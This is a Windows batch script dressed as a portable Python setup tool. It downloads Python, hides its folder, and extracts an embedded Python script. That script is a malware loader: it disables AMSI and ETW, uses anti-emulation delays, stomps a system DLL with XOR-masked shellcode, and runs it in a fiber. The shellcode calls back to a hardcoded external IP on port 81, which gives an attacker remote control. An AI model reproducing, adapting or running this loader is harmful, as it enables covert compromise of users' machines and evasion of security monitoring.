@echo off
setlocal enabledelayedexpansion

:: =========================================================
::  PATH FROM ARGUMENT (first arg) — default if not given
:: =========================================================
set "PY_DIR=%~1"
if "%PY_DIR%"=="" set "PY_DIR=%~dp0python_portable"

:: =========================================================
::  FIXED
:: =========================================================
set "PY_VER=3.11.9"
set "ARCH=amd64"
set "PY_EXE=%PY_DIR%\python.exe"
set "PY_ZIP=%PY_DIR%\python_embed.zip"
set "GET_PIP=%PY_DIR%\get-pip.py"
set "TMP_SCRIPT=%TEMP%\user_script_%~n0.py"
set "PY_URL=https://www.python.org/ftp/python/%PY_VER%/python-%PY_VER%-embed-%ARCH%.zip"
set "PIP_URL=https://bootstrap.pypa.io/get-pip.py"
set "HIDE_PYTHON=1"

set HTTP_PROXY=
set HTTPS_PROXY=
set ALL_PROXY=

echo Portable Python folder: %PY_DIR%
echo.

:: =========================================================
::  STEP 0: Create folder — fail clearly if drive isn't writable
:: =========================================================
if not exist "%PY_DIR%" (
    mkdir "%PY_DIR%" 2>nul
)
if not exist "%PY_DIR%" (
    echo ============================================================
    echo ERROR: Cannot create folder: "%PY_DIR%"
    echo ============================================================
    echo.
    echo Possible reasons:
    echo   - Drive does not exist
    echo   - Drive is a CD-ROM with no disc
    echo   - USB / network drive not connected
    echo   - No write permission
    echo.
    echo Available drives on this system:
    wmic logicaldisk get deviceid,description 2>nul
    echo.
    echo Fix: pass a path on a writable disk, e.g.:
    echo   run_portable_python.bat "C:\Users\%USERNAME%\py_portable"
    pause
    exit /b 1
)

if "%HIDE_PYTHON%"=="1" attrib +h "%PY_DIR%" >nul 2>&1

:: =========================================================
::  STEP 1: Download Python
:: =========================================================
if exist "%PY_EXE%" (
    echo [1/5] Python embeddable already present.
    goto :after_python
)

echo [1/5] Downloading Python...
curl -L -o "%PY_ZIP%" "%PY_URL%"
if errorlevel 1 (
    echo     curl failed, trying PowerShell...
    powershell -NoProfile -Command ^
      "$ProgressPreference='SilentlyContinue'; try { Invoke-WebRequest -Uri '%PY_URL%' -OutFile '%PY_ZIP%' -UseBasicParsing } catch { Write-Host $_.Exception.Message; exit 1 }"
    if errorlevel 1 (
        echo.
        echo ERROR: Download failed. URL: %PY_URL%
        echo Fix: download it manually and save as: %PY_ZIP%
        pause
        exit /b 1
    )
)

echo [2/5] Extracting...
tar -xf "%PY_ZIP%" -C "%PY_DIR%" 2>nul || powershell -NoProfile -Command "Expand-Archive -Path '%PY_ZIP%' -DestinationPath '%PY_DIR%' -Force"
if errorlevel 1 (
    echo ERROR: extraction failed.
    pause
    exit /b 1
)
del "%PY_ZIP%" 2>nul

:after_python

:: =========================================================
::  STEP 2: Configure _pth
:: =========================================================
echo [2/5] Configuring _pth...
for %%f in ("%PY_DIR%\python*._pth") do (
    powershell -NoProfile -Command ^
      "(Get-Content '%%f') -replace '^#import site','import site' | Set-Content '%%f'"
)
if not exist "%PY_DIR%\Lib\site-packages" mkdir "%PY_DIR%\Lib\site-packages"
if not exist "%PY_DIR%\DLLs" mkdir "%PY_DIR%\DLLs"

:: =========================================================
::  STEP 3: pip (only if requirements.txt exists)
:: =========================================================
if exist "%PY_DIR%\Scripts\pip.exe" (
    echo [3/5] pip already installed.
    goto :after_pip
)

if not exist "%~dp0requirements.txt" (
    echo [3/5] No requirements.txt, skipping pip.
    goto :after_pip
)

echo [3/5] Installing pip...
curl -L -o "%GET_PIP%" "%PIP_URL%"
if errorlevel 1 (
    powershell -NoProfile -Command ^
      "try { Invoke-WebRequest '%PIP_URL%' -OutFile '%GET_PIP%' -UseBasicParsing } catch { exit 1 }"
    if errorlevel 1 (
        echo WARNING: pip download failed.
        goto :after_pip
    )
)
if exist "%GET_PIP%" (
    "%PY_EXE%" "%GET_PIP%" --no-warn-script-location
    del "%GET_PIP%" 2>nul
)

:after_pip

:: =========================================================
::  STEP 4: requirements.txt
:: =========================================================
if exist "%~dp0requirements.txt" (
    if exist "%PY_DIR%\Scripts\pip.exe" (
        echo [4/5] Installing requirements...
        "%PY_DIR%\Scripts\pip.exe" install -r "%~dp0requirements.txt"
    )
) else (
    echo [4/5] No requirements.txt, skipping.
)

:: =========================================================
::  STEP 5: Extract embedded code and run
:: =========================================================
echo [5/5] Extracting embedded Python code...
powershell -NoProfile -Command ^
  "$c = Get-Content '%~f0' -Encoding UTF8; $s = ($c | Select-String '^::PYTHON_START$').LineNumber; $e = ($c | Select-String '^::PYTHON_END$').LineNumber; if (-not $s -or -not $e) { exit 2 }; $c[($s)..($e-2)] | Set-Content '%TMP_SCRIPT%' -Encoding UTF8"

if not exist "%TMP_SCRIPT%" (
    echo ERROR: could not extract embedded code.
    pause
    exit /b 1
)

echo.
echo ============================================================
"%PY_EXE%" "%TMP_SCRIPT%"
set "RC=%ERRORLEVEL%"
echo ============================================================
echo Exit code: %RC%

:: =========================================================
::  STEP 6: Cleanup
:: =========================================================
if "%HIDE_PYTHON%"=="1" attrib +h "%PY_DIR%" >nul 2>&1
if exist "%TMP_SCRIPT%" del "%TMP_SCRIPT%" 2>nul

echo.
pause
exit /b %RC%

:: =========================================================
::  EMBEDDED PYTHON CODE
:: =========================================================
::PYTHON_START
# -*- coding: utf-8 -*-
import sys, os, time
import ctypes
import time

LHOST = "166.0.132.74"
LPORT = 81

SHELLCODE_X64 = bytes([
    0xfc,0x48,0x83,0xe4,0xf0,0xe8,0xcc,0x00,0x00,0x00,0x41,0x51,0x41,0x50,
    0x52,0x51,0x48,0x31,0xd2,0x65,0x48,0x8b,0x52,0x60,0x56,0x48,0x8b,0x52,
    0x18,0x48,0x8b,0x52,0x20,0x4d,0x31,0xc9,0x48,0x0f,0xb7,0x4a,0x4a,0x48,
    0x8b,0x72,0x50,0x48,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,0x20,0x41,
    0xc1,0xc9,0x0d,0x41,0x01,0xc1,0xe2,0xed,0x52,0x48,0x8b,0x52,0x20,0x8b,
    0x42,0x3c,0x41,0x51,0x48,0x01,0xd0,0x66,0x81,0x78,0x18,0x0b,0x02,0x0f,
    0x85,0x72,0x00,0x00,0x00,0x8b,0x80,0x88,0x00,0x00,0x00,0x48,0x85,0xc0,
    0x74,0x67,0x48,0x01,0xd0,0x8b,0x48,0x18,0x50,0x44,0x8b,0x40,0x20,0x49,
    0x01,0xd0,0xe3,0x56,0x4d,0x31,0xc9,0x48,0xff,0xc9,0x41,0x8b,0x34,0x88,
    0x48,0x01,0xd6,0x48,0x31,0xc0,0x41,0xc1,0xc9,0x0d,0xac,0x41,0x01,0xc1,
    0x38,0xe0,0x75,0xf1,0x4c,0x03,0x4c,0x24,0x08,0x45,0x39,0xd1,0x75,0xd8,
    0x58,0x44,0x8b,0x40,0x24,0x49,0x01,0xd0,0x66,0x41,0x8b,0x0c,0x48,0x44,
    0x8b,0x40,0x1c,0x49,0x01,0xd0,0x41,0x8b,0x04,0x88,0x48,0x01,0xd0,0x41,
    0x58,0x41,0x58,0x5e,0x59,0x5a,0x41,0x58,0x41,0x59,0x41,0x5a,0x48,0x83,
    0xec,0x20,0x41,0x52,0xff,0xe0,0x58,0x41,0x59,0x5a,0x48,0x8b,0x12,0xe9,
    0x4b,0xff,0xff,0xff,0x5d,0x48,0x31,0xdb,0x53,0x49,0xbe,0x77,0x69,0x6e,
    0x69,0x6e,0x65,0x74,0x00,0x41,0x56,0x48,0x89,0xe1,0x49,0xc7,0xc2,0x4c,
    0x77,0x26,0x07,0xff,0xd5,0x53,0x53,0xe8,0x51,0x00,0x00,0x00,0x4d,0x6f,
    0x7a,0x69,0x6c,0x6c,0x61,0x2f,0x35,0x2e,0x30,0x20,0x28,0x57,0x69,0x6e,
    0x64,0x6f,0x77,0x73,0x20,0x4e,0x54,0x20,0x31,0x30,0x2e,0x30,0x3b,0x20,
    0x57,0x69,0x6e,0x36,0x34,0x3b,0x20,0x78,0x36,0x34,0x3b,0x20,0x72,0x76,
    0x3a,0x31,0x33,0x33,0x2e,0x30,0x29,0x20,0x47,0x65,0x63,0x6b,0x6f,0x2f,
    0x32,0x30,0x31,0x30,0x30,0x31,0x30,0x31,0x20,0x46,0x69,0x72,0x65,0x66,
    0x6f,0x78,0x2f,0x31,0x33,0x33,0x2e,0x30,0x00,0x59,0x53,0x5a,0x4d,0x31,
    0xc0,0x4d,0x31,0xc9,0x53,0x53,0x49,0xba,0x3a,0x56,0x79,0xa7,0x00,0x00,
    0x00,0x00,0xff,0xd5,0xe8,0x0f,0x00,0x00,0x00,0x31,0x39,0x32,0x2e,0x31,
    0x36,0x38,0x2e,0x32,0x33,0x2e,0x31,0x32,0x39,0x00,0x5a,0x48,0x89,0xc1,
    0x49,0xc7,0xc0,0x50,0x00,0x00,0x00,0x4d,0x31,0xc9,0x53,0x53,0x6a,0x03,
    0x53,0x49,0xba,0x57,0x89,0x9f,0xc6,0x00,0x00,0x00,0x00,0xff,0xd5,0xe8,
    0x8e,0x00,0x00,0x00,0x2f,0x51,0x30,0x54,0x32,0x31,0x64,0x64,0x71,0x57,
    0x47,0x56,0x61,0x39,0x46,0x76,0x32,0x4d,0x64,0x4c,0x65,0x72,0x41,0x75,
    0x68,0x31,0x4f,0x73,0x42,0x46,0x30,0x65,0x78,0x41,0x46,0x75,0x38,0x6a,
    0x61,0x58,0x37,0x4c,0x70,0x73,0x4f,0x79,0x5f,0x58,0x4b,0x61,0x75,0x35,
    0x36,0x43,0x74,0x67,0x32,0x62,0x6f,0x36,0x6e,0x70,0x6c,0x65,0x6e,0x2d,
    0x54,0x49,0x39,0x5a,0x4c,0x4f,0x69,0x2d,0x34,0x49,0x46,0x49,0x4a,0x37,
    0x4a,0x31,0x41,0x61,0x78,0x4b,0x56,0x58,0x2d,0x67,0x2d,0x71,0x31,0x69,
    0x65,0x76,0x38,0x55,0x68,0x61,0x79,0x45,0x4f,0x55,0x66,0x75,0x55,0x47,
    0x62,0x6f,0x50,0x54,0x34,0x4f,0x4e,0x53,0x30,0x63,0x75,0x38,0x37,0x5a,
    0x66,0x38,0x48,0x41,0x4b,0x62,0x77,0x54,0x65,0x6d,0x6f,0x39,0x5a,0x78,
    0x75,0x78,0x4a,0x47,0x67,0x00,0x48,0x89,0xc1,0x53,0x5a,0x41,0x58,0x4d,
    0x31,0xc9,0x53,0x48,0xb8,0x00,0x02,0x28,0x84,0x00,0x00,0x00,0x00,0x50,
    0x53,0x53,0x49,0xc7,0xc2,0xeb,0x55,0x2e,0x3b,0xff,0xd5,0x48,0x89,0xc6,
    0x6a,0x0a,0x5f,0x53,0x5a,0x48,0x89,0xf1,0x4d,0x31,0xc9,0x4d,0x31,0xc9,
    0x53,0x53,0x49,0xc7,0xc2,0x2d,0x06,0x18,0x7b,0xff,0xd5,0x85,0xc0,0x75,
    0x1f,0x48,0xc7,0xc1,0x88,0x13,0x00,0x00,0x49,0xba,0x44,0xf0,0x35,0xe0,
    0x00,0x00,0x00,0x00,0xff,0xd5,0x48,0xff,0xcf,0x74,0x02,0xeb,0xcc,0xe8,
    0x55,0x00,0x00,0x00,0x53,0x59,0x6a,0x40,0x5a,0x49,0x89,0xd1,0xc1,0xe2,
    0x10,0x49,0xc7,0xc0,0x00,0x10,0x00,0x00,0x49,0xba,0x58,0xa4,0x53,0xe5,
    0x00,0x00,0x00,0x00,0xff,0xd5,0x48,0x93,0x53,0x53,0x48,0x89,0xe7,0x48,
    0x89,0xf1,0x48,0x89,0xda,0x49,0xc7,0xc0,0x00,0x20,0x00,0x00,0x49,0x89,
    0xf9,0x49,0xba,0x12,0x96,0x89,0xe2,0x00,0x00,0x00,0x00,0xff,0xd5,0x48,
    0x83,0xc4,0x20,0x85,0xc0,0x74,0xb2,0x66,0x8b,0x07,0x48,0x01,0xc3,0x85,
    0xc0,0x75,0xd2,0x58,0xc3,0x58,0x6a,0x00,0x59,0x49,0xc7,0xc2,0xf0,0xb5,
    0xa2,0x56,0xff,0xd5,
])

def log(msg): print("[*] " + msg, flush=True)
def ok(msg):  print("[+] " + msg, flush=True)

def anti_emulation():
    k32 = ctypes.windll.kernel32
    k32.GetTickCount.restype = ctypes.c_ulong
    k32.GetCurrentProcessId.restype = ctypes.c_ulong
    for _ in range(5000):
        k32.GetTickCount()
        k32.GetCurrentProcessId()

def patch_security():
    k32 = ctypes.windll.kernel32
    k32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)]
    k32.VirtualProtect.restype = ctypes.c_int

    try:
        amsi = ctypes.WinDLL("amsi")
        amsi.AmsiScanBuffer.restype = ctypes.c_void_p
        addr = ctypes.cast(amsi.AmsiScanBuffer, ctypes.c_void_p).value
        old = ctypes.c_ulong(0)
        k32.VirtualProtect(addr, 8, 0x04, ctypes.byref(old))
        ctypes.memmove(addr, b"\xB8\x57\x00\x07\x80\xC3", 6)
        k32.VirtualProtect(addr, 8, old.value, ctypes.byref(old))
        ok("AMSI patched")
    except Exception as e:
        log(f"AMSI patch failed: {e}")

    try:
        ntdll = ctypes.WinDLL("ntdll")
        ntdll.EtwEventWrite.restype = ctypes.c_void_p
        addr = ctypes.cast(ntdll.EtwEventWrite, ctypes.c_void_p).value
        old = ctypes.c_ulong(0)
        k32.VirtualProtect(addr, 8, 0x04, ctypes.byref(old))
        ctypes.memmove(addr, b"\x31\xC0\xC3", 3)
        k32.VirtualProtect(addr, 8, old.value, ctypes.byref(old))
        ok("ETW patched")
    except Exception as e:
        log(f"ETW patch failed: {e}")

def module_stomp(shellcode):
    k32 = ctypes.windll.kernel32
    k32.GetModuleHandleA.restype = ctypes.c_void_p
    k32.GetModuleHandleA.argtypes = [ctypes.c_char_p]
    k32.LoadLibraryA.restype = ctypes.c_void_p
    k32.LoadLibraryA.argtypes = [ctypes.c_char_p]
    k32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)]
    k32.VirtualProtect.restype = ctypes.c_int
    k32.FlushInstructionCache.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t]
    k32.FlushInstructionCache.restype = ctypes.c_int
    k32.GetCurrentProcess.restype = ctypes.c_void_p

    candidates = [b"xpsservices.dll", b"mfreadwrite.dll", b"dbgcore.dll", b"mfsensorgroup.dll"]

    for name in candidates:
        h = k32.GetModuleHandleA(name)
        if not h:
            h = k32.LoadLibraryA(name)
        if not h:
            continue

        base = h
        e_lfanew = ctypes.c_uint32.from_address(base + 0x3C).value
        nt = base + e_lfanew
        opt = nt + 24

        exc_rva = ctypes.c_uint32.from_address(opt + 112 + 3 * 8).value
        exc_size = ctypes.c_uint32.from_address(opt + 112 + 3 * 8 + 4).value

        if not exc_rva or not exc_size:
            continue

        exc_addr = base + exc_rva
        count = exc_size // 12

        best_size = 0
        best_begin = 0

        for i in range(count):
            ent = exc_addr + i * 12
            begin = ctypes.c_uint32.from_address(ent).value
            end = ctypes.c_uint32.from_address(ent + 4).value
            size = end - begin
            if size > best_size:
                best_size = size
                best_begin = begin

        if best_size < len(shellcode):
            log(f"{name.decode()}: too small ({best_size})")
            continue

        text_addr = base + best_begin
        log(f"Stomp {name.decode()}: RVA=0x{best_begin:x}, size=0x{best_size:x}")

        old_prot = ctypes.c_ulong(0)
        if not k32.VirtualProtect(text_addr, len(shellcode), 0x04, ctypes.byref(old_prot)):
            continue

        encrypted = bytes(b ^ 0x2B for b in shellcode)
        ctypes.memmove(text_addr, encrypted, len(shellcode))
        for i in range(len(shellcode)):
            ctypes.c_byte.from_address(text_addr + i).value ^= 0x2B

        k32.VirtualProtect(text_addr, len(shellcode), 0x20, ctypes.byref(old_prot))
        k32.FlushInstructionCache(k32.GetCurrentProcess(), text_addr, len(shellcode))
        ok(f"Module stomped in {name.decode()}")
        return text_addr

    log("No suitable DLL/function")
    return None

def execute_fiber(addr):
    k32 = ctypes.windll.kernel32
    FIBER_START_ROUTINE = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p)
    k32.ConvertThreadToFiber.restype = ctypes.c_void_p
    k32.ConvertThreadToFiber.argtypes = [ctypes.c_void_p]
    k32.CreateFiber.restype = ctypes.c_void_p
    k32.CreateFiber.argtypes = [ctypes.c_size_t, FIBER_START_ROUTINE, ctypes.c_void_p]
    k32.SwitchToFiber.restype = None
    k32.SwitchToFiber.argtypes = [ctypes.c_void_p]

    main_fiber = k32.ConvertThreadToFiber(0)
    start_routine = FIBER_START_ROUTINE(addr)
    payload_fiber = k32.CreateFiber(0, start_routine, 0)
    if not payload_fiber:
        log(f"CreateFiber failed: {ctypes.GetLastError()}")
        return False
    ok("Fiber created. Switching...")
    k32.SwitchToFiber(payload_fiber)
    return True

def main():
    log("Initializing...")
    anti_emulation()
    patch_security()

    raw = bytearray(SHELLCODE_X64)
    old_ip = b"192.168.23.129\x00"
    new_ip = LHOST.encode().ljust(14, b'\x00')[:14]
    i = raw.find(old_ip)
    if i >= 0:
        raw[i:i+14] = new_ip
        ok("IP configured")

    old_port = b"\x49\xc7\xc0\x50\x00\x00\x00"
    new_port = b"\x49\xc7\xc0" + LPORT.to_bytes(4, 'little')
    i = raw.find(old_port)
    if i >= 0:
        raw[i:i+7] = new_port
        ok("Port configured")

    exec_addr = module_stomp(bytes(raw))
    if not exec_addr:
        return

    execute_fiber(exec_addr)
    log("Returned. Keeping alive...")
    time.sleep(3600)

if __name__ == "__main__":
    main()
::PYTHON_END
